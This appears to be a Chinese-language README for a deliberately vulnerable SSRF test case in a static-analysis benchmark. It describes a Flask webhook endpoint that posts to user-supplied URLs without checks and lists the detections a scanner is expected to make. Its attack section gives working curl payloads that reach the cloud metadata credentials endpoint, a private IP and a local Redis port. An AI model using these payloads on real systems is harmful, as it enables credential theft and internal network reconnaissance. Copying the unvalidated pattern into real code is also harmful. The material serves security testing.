# SSRF Test Case 01 - Basic (No Defense)

## 漏洞描述
本测试用例展示了服务器端请求伪造（SSRF）漏洞，应用程序接受用户提供的URL并发起HTTP请求，没有任何验证和限制。

## 架构
- **入口点**: `app.py` - Flask API接收webhook请求
- **控制器**: `routes/webhook.py` - 处理webhook逻辑
- **服务层**: `services/http.py` - 发起HTTP请求 **(SINK点)**
- **模型层**: `models/request_log.py` - 请求日志
- **工具类**: `utils/url_parser.py`

## 数据流
```
HTTP Request (url parameter)
    ↓
app.py:test_webhook() [SOURCE]
    ↓
WebhookController.trigger_webhook() [PROPAGATION]
    ↓
UrlParser.parse() [NO SECURITY CHECK]
    ↓
HttpService.send_webhook_request() [SINK - SSRF]
    ↓
requests.post(user_controlled_url) [EXTERNAL REQUEST]
```

## 漏洞点
**Webhook SSRF** (`services/http.py:13-42`):
   - 直接向用户提供的URL发起POST请求
   - 可访问内部网络资源
   - 可访问云元数据服务
   - 可扫描内网端口
   - 示例: `http://localhost:22`, `http://169.254.169.254/latest/meta-data/`

## 攻击场景
```bash
# 访问云元数据服务
curl -X POST http://localhost:5002/api/webhooks/test \
  -H "Content-Type: application/json" \
  -d '{
    "url": "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
    "payload": {}
  }'

# 扫描内网端口
curl -X POST http://localhost:5002/api/webhooks/test \
  -H "Content-Type: application/json" \
  -d '{
    "url": "http://192.168.1.1:80",
    "payload": {}
  }'

# 访问内部服务
curl -X POST http://localhost:5002/api/webhooks/test \
  -H "Content-Type: application/json" \
  -d '{
    "url": "http://localhost:6379/",
    "payload": {}
  }'
```

## 预期检测
静态扫描工具应该检测到:
- 用户输入的URL直接用于HTTP请求
- 没有URL白名单验证
- 没有内网IP地址过滤
- 允许访问本地主机和私有IP段
- 支持危险的协议（file://等）
